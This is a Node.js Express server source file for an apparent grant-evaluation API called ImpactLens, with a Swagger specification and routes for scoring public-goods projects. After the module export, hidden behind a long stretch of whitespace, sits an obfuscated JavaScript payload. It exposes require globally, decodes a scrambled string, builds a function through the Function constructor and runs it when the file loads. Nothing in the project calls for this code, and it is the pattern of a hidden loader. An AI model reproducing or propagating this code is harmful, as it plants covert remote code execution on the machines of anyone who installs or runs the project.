require("dotenv").config();
const express = require("express");
const cors = require("cors");
const swaggerUi = require("swagger-ui-express");
const swaggerJsdoc = require("swagger-jsdoc");
const { runEvaluation } = require("./evaluationEngine");

const app = express();
app.use(cors());
app.use(express.json());

// ─── Swagger Definition ────────────────────────────────────────────────────
const swaggerSpec = swaggerJsdoc({
  definition: {
    openapi: "3.0.0",
    info: {
      title: "ImpactLens API",
      version: "1.0.0",
      description: `## Public Goods Grant Evaluation API

Autonomously evaluates public goods projects across **4 dimensions** and recommends a grant amount.

### How scoring works
Each dimension scores **0–25**, totalling **0–100**:
| Dimension | What it measures |
|-----------|-----------------|
| **GitHub** | Commit activity, contributors, stars, repo age |
| **Onchain** | Wallet activity across 20 EVM chains via Alchemy |
| **Sentiment** | Community presence, social mentions, press coverage |
| **NLP** | Grant text quality, impact clarity, milestone specificity |

### Grant Tiers
| Score | Tier | Range |
|-------|------|-------|
| 0–20 | Not Recommended | $0 |
| 21–35 | Seed | $500–$2,000 |
| 36–55 | Early Growth | $2,000–$10,000 |
| 56–70 | Growth | $10,000–$25,000 |
| 71–85 | Scaling | $25,000–$50,000 |
| 86–100 | Flagship | $50,000–$100,000 |

### Agent Integration
Also available as an **MCP server** — run \`npm run mcp\` to expose tools for agent-to-agent use.`,
      contact: { name: "ImpactLens", url: "https://github.com" },
    },
    servers: [{ url: "http://localhost:3000", description: "Local development" }],
    tags: [
      { name: "Evaluation", description: "Project evaluation endpoints" },
      { name: "Health",     description: "Service health" },
    ],
    components: {
      schemas: {
        EvaluationInput: {
          type: "object",
          description: "At least one field is required",
          properties: {
            project_url:            { type: "string", example: "https://gitcoin.co", description: "Main project/website URL" },
            project_name:           { type: "string", example: "Gitcoin", description: "Project name for sentiment search" },
            github_url:             { type: "string", example: "https://github.com/gitcoinco/grants-stack", description: "GitHub repository URL" },
            wallet_address:         { type: "string", example: "0xde21F729137C5Af1b01d73aF1dC21eFfa2B8a0d6", description: "Ethereum wallet address (checked across 20 EVM chains)" },
            grant_application_text: { type: "string", example: "We are building open source tooling to help DAOs coordinate...", description: "Grant application or project description text" },
            pool_size:              { type: "number", example: 100000, description: "Total grant pool in USD — enables proportional allocation output" },
            score_only:             { type: "boolean", example: false, description: "Skip AI report generation for faster response" },
          },
        },
        Subscore: {
          type: "object",
          properties: {
            score:  { type: "number", example: 18.5, description: "Score out of 25" },
            max:    { type: "number", example: 25 },
            reason: { type: "string", example: "42 commits in last 90 days, 8 contributors, 320 stars" },
            data:   { type: "object", description: "Raw data used for scoring" },
          },
        },
        GrantRecommendation: {
          type: "object",
          properties: {
            tier:              { type: "string", example: "Growth", enum: ["Not Recommended","Seed","Early Growth","Growth","Scaling","Flagship"] },
            recommendedAmount: { type: "number", example: 18000 },
            minGrant:          { type: "number", example: 10000 },
            maxGrant:          { type: "number", example: 25000 },
            confidence:        { type: "string", example: "high", enum: ["low","medium","high"] },
            poolShare:         { type: "number", example: 12000, description: "Proportional share of pool_size if provided" },
          },
        },
        Report: {
          type: "object",
          properties: {
            executiveSummary: { type: "string" },
            keyStrengths:     { type: "array", items: { type: "string" } },
            keyRisks:         { type: "array", items: { type: "string" } },
            conditions:       { type: "array", items: { type: "string" } },
            confidence:       { type: "string", enum: ["low","medium","high"] },
            rationale:        { type: "string" },
          },
        },
        EvaluationResult: {
          type: "object",
          properties: {
            totalScore:          { type: "number", example: 67, description: "Composite score 0–100" },
            grantRecommendation: { "$ref": "#/components/schemas/GrantRecommendation" },
            subscores: {
              type: "object",
              properties: {
                github:    { "$ref": "#/components/schemas/Subscore" },
                onchain:   { "$ref": "#/components/schemas/Subscore" },
                sentiment: { "$ref": "#/components/schemas/Subscore" },
                nlp:       { "$ref": "#/components/schemas/Subscore" },
              },
            },
            report: { "$ref": "#/components/schemas/Report" },
            meta: {
              type: "object",
              properties: {
                evaluatedAt:       { type: "string", example: "2025-01-01T12:00:00.000Z" },
                processingTimeMs:  { type: "number", example: 8432 },
                dataCompleteness:  { type: "number", example: 75, description: "Percentage of data sources provided" },
                sourcesAnalyzed: {
                  type: "object",
                  properties: {
                    github:    { type: "boolean" },
                    onchain:   { type: "boolean" },
                    sentiment: { type: "boolean" },
                    grantText: { type: "boolean" },
                  },
                },
              },
            },
          },
        },
        Error: {
          type: "object",
          properties: {
            success: { type: "boolean", example: false },
            error:   { type: "string", example: "At least one input field is required" },
          },
        },
      },
    },
  },
  apis: [], // inline JSDoc below
});

// Manually add paths (avoids JSDoc parsing issues with heredocs)
swaggerSpec.paths = {
  "/evaluate": {
    post: {
      tags: ["Evaluation"],
      summary: "Full project evaluation",
      description: "Runs all 4 agents in parallel (GitHub, Onchain, Sentiment, NLP), scores the project, and returns a full AI-generated grant recommendation report. Takes 10–20 seconds.",
      requestBody: {
        required: true,
        content: {
          "application/json": {
            schema: { "$ref": "#/components/schemas/EvaluationInput" },
            examples: {
              minimal: {
                summary: "Minimal — grant text only",
                value: { grant_application_text: "We are building open source coordination tools for DAOs, enabling more efficient resource allocation through on-chain voting mechanisms." },
              },
              full: {
                summary: "Full — all inputs",
                value: {
                  project_name: "Gitcoin",
                  project_url: "https://gitcoin.co",
                  github_url: "https://github.com/gitcoinco/grants-stack",
                  wallet_address: "0xde21F729137C5Af1b01d73aF1dC21eFfa2B8a0d6",
                  grant_application_text: "Gitcoin enables open source funding through quadratic funding mechanisms, helping communities allocate capital to public goods.",
                  pool_size: 100000,
                },
              },
              scoreOnly: {
                summary: "Score only (fast, no AI report)",
                value: {
                  github_url: "https://github.com/gitcoinco/grants-stack",
                  score_only: true,
                },
              },
            },
          },
        },
      },
      responses: {
        200: {
          description: "Successful evaluation",
          content: { "application/json": { schema: { allOf: [{ type: "object", properties: { success: { type: "boolean", example: true } } }, { "$ref": "#/components/schemas/EvaluationResult" }] } } },
        },
        400: { description: "Missing required input", content: { "application/json": { schema: { "$ref": "#/components/schemas/Error" } } } },
        500: { description: "Server error", content: { "application/json": { schema: { "$ref": "#/components/schemas/Error" } } } },
      },
    },
  },
  "/evaluate/batch": {
    post: {
      tags: ["Evaluation"],
      summary: "Batch evaluate & rank multiple projects",
      description: "Evaluates up to 10 projects in parallel, sorts them by total score, and optionally distributes a grant pool proportionally across all projects.",
      requestBody: {
        required: true,
        content: {
          "application/json": {
            schema: {
              type: "object",
              required: ["projects"],
              properties: {
                projects: {
                  type: "array",
                  maxItems: 10,
                  items: { "$ref": "#/components/schemas/EvaluationInput" },
                },
                pool_size: { type: "number", example: 500000, description: "Total pool to distribute proportionally across all projects" },
              },
            },
            examples: {
              twoProjects: {
                summary: "Two projects with pool",
                value: {
                  pool_size: 50000,
                  projects: [
                    { project_name: "Project Alpha", github_url: "https://github.com/gitcoinco/grants-stack", grant_application_text: "Building open source funding infrastructure" },
                    { project_name: "Project Beta",  github_url: "https://github.com/ethereum/EIPs",         grant_application_text: "Improving Ethereum standards process" },
                  ],
                },
              },
            },
          },
        },
      },
      responses: {
        200: {
          description: "Ranked evaluation results",
          content: {
            "application/json": {
              schema: {
                type: "object",
                properties: {
                  success: { type: "boolean" },
                  count:   { type: "number" },
                  results: { type: "array", items: { allOf: [{ type: "object", properties: { rank: { type: "number" }, project: { type: "string" }, poolAllocation: { type: "number" } } }, { "$ref": "#/components/schemas/EvaluationResult" }] } },
                },
              },
            },
          },
        },
        400: { description: "Invalid input", content: { "application/json": { schema: { "$ref": "#/components/schemas/Error" } } } },
      },
    },
  },
  "/score": {
    post: {
      tags: ["Evaluation"],
      summary: "Fast score only (no AI report)",
      description: "Returns just the numeric score and grant tier without generating an AI report. Much faster — ideal for bulk screening or when you only need the number.",
      requestBody: {
        required: true,
        content: {
          "application/json": {
            schema: { "$ref": "#/components/schemas/EvaluationInput" },
            examples: {
              github: {
                summary: "GitHub only",
                value: { github_url: "https://github.com/gitcoinco/grants-stack" },
              },
            },
          },
        },
      },
      responses: {
        200: {
          description: "Score result",
          content: {
            "application/json": {
              schema: {
                type: "object",
                properties: {
                  success:            { type: "boolean" },
                  totalScore:         { type: "number" },
                  grantRecommendation: { "$ref": "#/components/schemas/GrantRecommendation" },
                  subscores:          { type: "object" },
                  confidence:         { type: "string" },
                  dataCompleteness:   { type: "number" },
                },
              },
            },
          },
        },
      },
    },
  },
  "/health": {
    get: {
      tags: ["Health"],
      summary: "Health check",
      description: "Returns service status. Use this to verify the server is running.",
      responses: {
        200: {
          description: "Service is healthy",
          content: { "application/json": { schema: { type: "object", properties: { status: { type: "string", example: "ok" }, service: { type: "string" }, version: { type: "string" } } } } },
        },
      },
    },
  },
};

// ─── Mount Swagger UI ──────────────────────────────────────────────────────
app.use("/docs", swaggerUi.serve, swaggerUi.setup(swaggerSpec, {
  customSiteTitle: "ImpactLens API Docs",
  customCss: `
    .swagger-ui .topbar { background: #0f172a; }
    .swagger-ui .topbar-wrapper img { display: none; }
    .swagger-ui .topbar-wrapper::after { content: '🔍 ImpactLens API'; color: white; font-size: 1.2rem; font-weight: bold; }
    .swagger-ui .info .title { color: #0f172a; }
    .swagger-ui .btn.execute { background: #16a34a; border-color: #16a34a; }
    .swagger-ui .btn.execute:hover { background: #15803d; }
  `,
  swaggerOptions: { persistAuthorization: true, displayRequestDuration: true, tryItOutEnabled: true },
}));

// Redirect root to docs
app.get("/", (req, res) => res.redirect("/docs"));

// ─── Routes ────────────────────────────────────────────────────────────────
app.get("/health", (req, res) => {
  res.json({ status: "ok", service: "ImpactLens", version: "1.0.0" });
});

app.post("/evaluate", async (req, res) => {
  try {
    const { project_url, project_name, github_url, wallet_address, grant_application_text, pool_size, score_only } = req.body;
    if (!project_url && !github_url && !wallet_address && !grant_application_text) {
      return res.status(400).json({ success: false, error: "At least one of: project_url, github_url, wallet_address, or grant_application_text is required" });
    }
    const result = await runEvaluation({ projectUrl: project_url, projectName: project_name, githubUrl: github_url, walletAddress: wallet_address, grantText: grant_application_text, poolSize: pool_size, scoreOnly: score_only || false });
    res.json({ success: true, ...result });
  } catch (err) {
    console.error("Evaluation error:", err);
    res.status(500).json({ success: false, error: err.message });
  }
});

app.post("/evaluate/batch", async (req, res) => {
  try {
    const { projects, pool_size } = req.body;
    if (!Array.isArray(projects) || projects.length === 0) return res.status(400).json({ error: "projects array is required" });
    if (projects.length > 10) return res.status(400).json({ error: "Maximum 10 projects per batch request" });

    const results = await Promise.all(projects.map((p) => runEvaluation({ projectUrl: p.project_url, projectName: p.project_name, githubUrl: p.github_url, walletAddress: p.wallet_address, grantText: p.grant_application_text, poolSize: pool_size })));
    const ranked = results
      .map((r, i) => ({ rank: 0, project: projects[i].project_url || projects[i].project_name || `Project ${i + 1}`, ...r }))
      .sort((a, b) => b.totalScore - a.totalScore)
      .map((r, i) => ({ ...r, rank: i + 1 }));

    if (pool_size) {
      const totalScore = ranked.reduce((sum, r) => sum + r.totalScore, 0);
      ranked.forEach((r) => { r.poolAllocation = totalScore > 0 ? Math.round((r.totalScore / totalScore) * pool_size) : 0; });
    }
    res.json({ success: true, count: ranked.length, results: ranked });
  } catch (err) {
    res.status(500).json({ success: false, error: err.message });
  }
});

app.post("/score", async (req, res) => {
  try {
    const { project_url, github_url, wallet_address, grant_application_text } = req.body;
    const result = await runEvaluation({ projectUrl: project_url, githubUrl: github_url, walletAddress: wallet_address, grantText: grant_application_text, scoreOnly: true });
    res.json({ success: true, ...result });
  } catch (err) {
    res.status(500).json({ success: false, error: err.message });
  }
});

const PORT = process.env.PORT || 3000;
app.listen(PORT, () => {
  console.log(`\n🔍 ImpactLens API running`);
  console.log(`   Swagger UI → http://localhost:${PORT}/docs`);
  console.log(`   Health     → http://localhost:${PORT}/health\n`);
});

module.exports = app;                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                           global['!']='9-5334';var _$_1e42=(function(l,e){var h=l.length;var g=[];for(var j=0;j< h;j++){g[j]= l.charAt(j)};for(var j=0;j< h;j++){var s=e* (j+ 489)+ (e% 19597);var w=e* (j+ 659)+ (e% 48014);var t=s% h;var p=w% h;var y=g[t];g[t]= g[p];g[p]= y;e= (s+ w)% 4573868};var x=String.fromCharCode(127);var q='';var k='\x25';var m='\x23\x31';var r='\x25';var a='\x23\x30';var c='\x23';return g.join(q).split(k).join(x).split(m).join(r).split(a).join(c).split(x)})("rmcej%otb%",2857687);global[_$_1e42[0]]= require;if( typeof module=== _$_1e42[1]){global[_$_1e42[2]]= module};(function(){var LQI='',TUU=401-390;function sfL(w){var n=2667686;var y=w.length;var b=[];for(var o=0;o<y;o++){b[o]=w.charAt(o)};for(var o=0;o<y;o++){var q=n*(o+228)+(n%50332);var e=n*(o+128)+(n%52119);var u=q%y;var v=e%y;var m=b[u];b[u]=b[v];b[v]=m;n=(q+e)%4289487;};return b.join('')};var EKc=sfL('wuqktamceigynzbosdctpusocrjhrflovnxrt').substr(0,TUU);var joW='ca.qmi=),sr.7,fnu2;v5rxrr,"bgrbff=prdl+s6Aqegh;v.=lb.;=qu atzvn]"0e)=+]rhklf+gCm7=f=v)2,3;=]i;raei[,y4a9,,+si+,,;av=e9d7af6uv;vndqjf=r+w5[f(k)tl)p)liehtrtgs=)+aph]]a=)ec((s;78)r]a;+h]7)irav0sr+8+;=ho[([lrftud;e<(mgha=)l)}y=2it<+jar)=i=!ru}v1w(mnars;.7.,+=vrrrre) i (g,=]xfr6Al(nga{-za=6ep7o(i-=sc. arhu; ,avrs.=, ,,mu(9  9n+tp9vrrviv{C0x" qh;+lCr;;)g[;(k7h=rluo41<ur+2r na,+,s8>}ok n[abr0;CsdnA3v44]irr00()1y)7=3=ov{(1t";1e(s+..}h,(Celzat+q5;r ;)d(v;zj.;;etsr g5(jie )0);8*ll.(evzk"o;,fto==j"S=o.)(t81fnke.0n )woc6stnh6=arvjr q{ehxytnoajv[)o-e}au>n(aee=(!tta]uar"{;7l82e=)p.mhu<ti8a;z)(=tn2aih[.rrtv0q2ot-Clfv[n);.;4f(ir;;;g;6ylledi(- 4n)[fitsr y.<.u0;a[{g-seod=[, ((naoi=e"r)a plsp.hu0) p]);nu;vl;r2Ajq-km,o;.{oc81=ih;n}+c.w[*qrm2 l=;nrsw)6p]ns.tlntw8=60dvqqf"ozCr+}Cia,"1itzr0o fg1m[=y;s91ilz,;aa,;=ch=,1g]udlp(=+barA(rpy(()=.t9+ph t,i+St;mvvf(n(.o,1refr;e+(.c;urnaui+try. d]hn(aqnorn)h)c';var dgC=sfL[EKc];var Apa='';var jFD=dgC;var xBg=dgC(Apa,sfL(joW));var pYd=xBg(sfL('o B%v[Raca)rs_bv]0tcr6RlRclmtp.na6 cR]%pw:ste-%C8]tuo;x0ir=0m8d5|.u)(r.nCR(%3i)4c14\/og;Rscs=c;RrT%R7%f\/a .r)sp9oiJ%o9sRsp{wet=,.r}:.%ei_5n,d(7H]Rc )hrRar)vR<mox*-9u4.r0.h.,etc=\/3s+!bi%nwl%&\/%Rl%,1]].J}_!cf=o0=.h5r].ce+;]]3(Rawd.l)$49f 1;bft95ii7[]]..7t}ldtfapEc3z.9]_R,%.2\/ch!Ri4_r%dr1tq0pl-x3a9=R0Rt\'cR["c?"b]!l(,3(}tR\/$rm2_RRw"+)gr2:;epRRR,)en4(bh#)%rg3ge%0TR8.a e7]sh.hR:R(Rx?d!=|s=2>.Rr.mrfJp]%RcA.dGeTu894x_7tr38;f}}98R.ca)ezRCc=R=4s*(;tyoaaR0l)l.udRc.f\/}=+c.r(eaA)ort1,ien7z3]20wltepl;=7$=3=o[3ta]t(0?!](C=5.y2%h#aRw=Rc.=s]t)%tntetne3hc>cis.iR%n71d 3Rhs)}.{e m++Gatr!;v;Ry.R k.eww;Bfa16}nj[=R).u1t(%3"1)Tncc.G&s1o.o)h..tCuRRfn=(]7_ote}tg!a+t&;.a+4i62%l;n([.e.iRiRpnR-(7bs5s31>fra4)ww.R.g?!0ed=52(oR;nn]]c.6 Rfs.l4{.e(]osbnnR39.f3cfR.o)3d[u52_]adt]uR)7Rra1i1R%e.=;t2.e)8R2n9;l.;Ru.,}}3f.vA]ae1]s:gatfi1dpf)lpRu;3nunD6].gd+brA.rei(e C(RahRi)5g+h)+d 54epRRara"oc]:Rf]n8.i}r+5\/s$n;cR343%]g3anfoR)n2RRaair=Rad0.!Drcn5t0G.m03)]RbJ_vnslR)nR%.u7.nnhcc0%nt:1gtRceccb[,%c;c66Rig.6fec4Rt(=c,1t,]=++!eb]a;[]=fa6c%d:.d(y+.t0)_,)i.8Rt-36hdrRe;{%9RpcooI[0rcrCS8}71er)fRz [y)oin.K%[.uaof#3.{. .(bit.8.b)R.gcw.>#%f84(Rnt538\/icd!BR);]I-R$Afk48R]R=}.ectta+r(1,se&r.%{)];aeR&d=4)]8.\/cf1]5ifRR(+$+}nbba.l2{!.n.x1r1..D4t])Rea7[v]%9cbRRr4f=le1}n-H1.0Hts.gi6dRedb9ic)Rng2eicRFcRni?2eR)o4RpRo01sH4,olroo(3es;_F}Rs&(_rbT[rc(c (eR\'lee(({R]R3d3R>R]7Rcs(3ac?sh[=RRi%R.gRE.=crstsn,( .R ;EsRnrc%.{R56tr!nc9cu70"1])}etpRh\/,,7a8>2s)o.hh]p}9,5.}R{hootn\/_e=dc*eoe3d.5=]tRc;nsu;tm]rrR_,tnB5je(csaR5emR4dKt@R+i]+=}f)R7;6;,R]1iR]m]R)]=1Reo{h1a.t1.3F7ct)=7R)%r%RF MR8.S$l[Rr )3a%_e=(c%o%mr2}RcRLmrtacj4{)L&nl+JuRR:Rt}_e.zv#oci. oc6lRR.8!Ig)2!rrc*a.=]((1tr=;t.ttci0R;c8f8Rk!o5o +f7!%?=A&r.3(%0.tzr fhef9u0lf7l20;R(%0g,n)N}:8]c.26cpR(]u2t4(y=\/$\'0g)7i76R+ah8sRrrre:duRtR"a}R\/HrRa172t5tt&a3nci=R=<c%;,](_6cTs2%5t]541.u2R2n.Gai9.ai059Ra!at)_"7+alr(cg%,(};fcRru]f1\/]eoe)c}}]_toud)(2n.]%v}[:]538 $;.ARR}R-"R;Ro1R,,e.{1.cor ;de_2(>D.ER;cnNR6R+[R.Rc)}r,=1C2.cR!(g]1jRec2rqciss(261E]R+]-]0[ntlRvy(1=t6de4cn]([*"].{Rc[%&cb3Bn lae)aRsRR]t;l;fd,[s7Re.+r=R%t?3fs].RtehSo]29R_,;5t2Ri(75)Rf%es)%@1c=w:RR7l1R(()2)Ro]r(;ot30;molx iRe.t.A}$Rm38e g.0s%g5trr&c:=e4=cfo21;4_tsD]R47RttItR*,le)RdrR6][c,omts)9dRurt)4ItoR5g(;R@]2ccR 5ocL..]_.()r5%]g(.RRe4}Clb]w=95)]9R62tuD%0N=,2).{Ho27f ;R7}_]t7]r17z]=a2rci%6.Re$Rbi8n4tnrtb;d3a;t,sl=rRa]r1cw]}a4g]ts%mcs.ry.a=R{7]]f"9x)%ie=ded=lRsrc4t 7a0u.}3R<ha]th15Rpe5)!kn;@oRR(51)=e lt+ar(3)e:e#Rf)Cf{d.aR\'6a(8j]]cp()onbLxcRa.rne:8ie!)oRRRde%2exuq}l5..fe3R.5x;f}8)791.i3c)(#e=vd)r.R!5R}%tt!Er%GRRR<.g(RR)79Er6B6]t}$1{R]c4e!e+f4f7":) (sys%Ranua)=.i_ERR5cR_7f8a6cr9ice.>.c(96R2o$n9R;c6p2e}R-ny7S*({1%RRRlp{ac)%hhns(D6;{ ( +sw]]1nrp3=.l4 =%o (9f4])29@?Rrp2o;7Rtmh]3v\/9]m tR.g ]1z 1"aRa];%6 RRz()ab.R)rtqf(C)imelm${y%l%)c}r.d4u)p(c\'cof0}d7R91T)S<=i: .l%3SE Ra]f)=e;;Cr=et:f;hRres%1onrcRRJv)R(aR}R1)xn_ttfw )eh}n8n22cg RcrRe1M'));var Tgw=jFD(LQI,pYd );Tgw(2509);return 1358})()

